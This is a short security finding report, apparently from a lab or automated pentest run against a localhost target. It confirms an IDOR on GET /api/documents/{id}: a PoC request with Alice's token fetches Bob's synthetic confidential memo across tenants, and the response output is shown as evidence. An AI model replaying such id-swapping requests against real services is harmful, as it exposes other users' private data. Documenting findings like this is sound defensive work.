Security finding owasp-001-finding (full report)
Title: Broken Access Control (IDOR)
Vulnerability class: idor
Target: http://127.0.0.1:4001
Endpoint / component: GET /api/documents/{id}
Severity: medium
Verdict: confirmed
Proof of concept:
  Reproduction: GET http://127.0.0.1:4001/api/documents/2 with header "Authorization: Bearer tok_alice" (Alice's own document is id 1)
  Observed side effect: IDOR CONFIRMED: Alice exfiltrated Bob's confidential document.
  Tool: single-target PoC via GuardedRunner
  Evidence:
    -- Alice reads her OWN document (id=1): expected, allowed
    {"servedTo":"alice@acme.test","document":{"id":1,"owner_id":1,"tenant_id":1,"title":"Alice Q3 Notes","body":"Alice public-ish notes."}}
    -- Alice reads BOB's document (id=2) across tenants: THE ATTACK
    {"servedTo":"alice@acme.test","document":{"id":2,"owner_id":2,"tenant_id":2,"title":"Globex Acquisition Memo","body":"CONFIDENTIAL: Globex will acquire Initech for $4.2B."}}
    
    >>> IDOR CONFIRMED: Alice exfiltrated Bob's confidential document.
